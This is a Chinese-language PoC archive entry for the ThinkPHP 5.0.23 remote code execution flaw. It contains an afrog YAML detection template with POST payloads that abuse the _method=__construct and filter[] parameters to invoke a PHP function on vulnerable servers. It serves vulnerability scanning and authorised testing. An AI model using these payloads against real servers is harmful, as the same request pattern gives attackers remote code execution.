---
title: 'thinkphp-5-0-23-index-php-method-rce: ThinkPHP 5.0.23 RCE'
cve: ''
severity: 高危
type: ''
vendor: 5none
product: ThinkPHP 5.0.23
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5-0-23-index-php-method-rce.yaml
biupoc_url: https://poc.biu.life/ti/AO0YgBgQtTW38KLRFVVmiSX_WxDAqmyNzBl8UQvFXnUJ9g6LacruAPhwiODcCYDfWaM-VZf36zXIE7pVB8_YMtDZj8Oy-pHrqlDTBbk
references:
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://www.sentinelone.com/vulnerability-database/cve-2018-25270/
- https://beaglesecurity.com/blog/vulnerability/thinkphp-5-0-23-rce.html
- https://www.exploit-db.com/exploits/46150
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://www.exploit-db.com/exploits/45978
- https://nsfocusglobal.com/thinkphp-5-0-5-0-23-5-1-0-5-1-31-and-5-2-remote-code-execution-vulnerability-handling-guide/
- https://github.com/chaitin/xray/blob/master/pocs/thinkphp5023-method-rce.yml
- https://nvd.nist.gov/vuln/detail/cve-2018-20062
- https://www.tenable.com/plugins/was/112564
---

# thinkphp-5-0-23-index-php-method-rce: ThinkPHP 5.0.23 RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AO0YgBgQtTW38KLRFVVmiSX_WxDAqmyNzBl8UQvFXnUJ9g6LacruAPhwiODcCYDfWaM-VZf36zXIE7pVB8_YMtDZj8Oy-pHrqlDTBbk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ThinkPHP 5.0.23
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Thinkphp5 5.0(<5.0.24) Remote Code Execution.

## PoC

```yaml
id: thinkphp-5-0-23-index-php-method-rce

info:
  name: ThinkPHP 5.0.23 RCE
  author: dr_set
  severity: critical
  verified: true
  description: Thinkphp5 5.0(<5.0.24) Remote Code Execution.
  tags: thinkphp,rce
  created: 2023/06/22

set:
  rHeader: randomLowercase(8)
  r1: randomLowercase(10)
rules:
  r0:
    request:
      method: POST
      path: /index.php?s=captcha
      body: |
        _method=__construct&filter[]=header&method=GET&server[REQUEST_METHOD]={{rHeader}}:{{r1}}
    expression: response.headers[rHeader].startsWith(r1)
  r1:
    request:
      method: POST
      path: /index.php?s=captcha
      body: |
        _method=__construct&filter[]=header&method=get&get[]={{rHeader}}:{{r1}}
    expression: response.headers[rHeader].startsWith(r1)
  r2:
    request:
      method: POST
      path: /index.php?s=index/index
      body: |
        s={{rHeader}}:{{r1}}&_method=__construct&method=&filter[]=header
    expression: response.headers[rHeader].startsWith(r1)
  r3:
    request:
      method: POST
      path: /
      body: |
        _method=__construct&filter[]=header&server[REQUEST_METHOD]={{rHeader}}:{{r1}}
    expression: response.headers[rHeader].startsWith(r1)
expression: r0() || r1() || r2() || r3()
```

独立文件：[`pocs/2025/2025_thinkphp-5-0-23-index-php-method-rce-thinkphp-5-0-23-rce.yaml`](../../pocs/2025/2025_thinkphp-5-0-23-index-php-method-rce-thinkphp-5-0-23-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/thinkphp-5-0-23-index-php-method-rce.yaml
- https://github.com/vulhub/vulhub/blob/master/thinkphp/5.0.23-rce/README.md
- https://www.sentinelone.com/vulnerability-database/cve-2018-25270/
- https://beaglesecurity.com/blog/vulnerability/thinkphp-5-0-23-rce.html
- https://www.exploit-db.com/exploits/46150
- https://pentest-tools.com/vulnerabilities-exploits/thinkphp-5023-remote-code-execution_27114
- https://www.exploit-db.com/exploits/45978
- https://nsfocusglobal.com/thinkphp-5-0-5-0-23-5-1-0-5-1-31-and-5-2-remote-code-execution-vulnerability-handling-guide/
- https://github.com/chaitin/xray/blob/master/pocs/thinkphp5023-method-rce.yml
- https://nvd.nist.gov/vuln/detail/cve-2018-20062
- https://www.tenable.com/plugins/was/112564
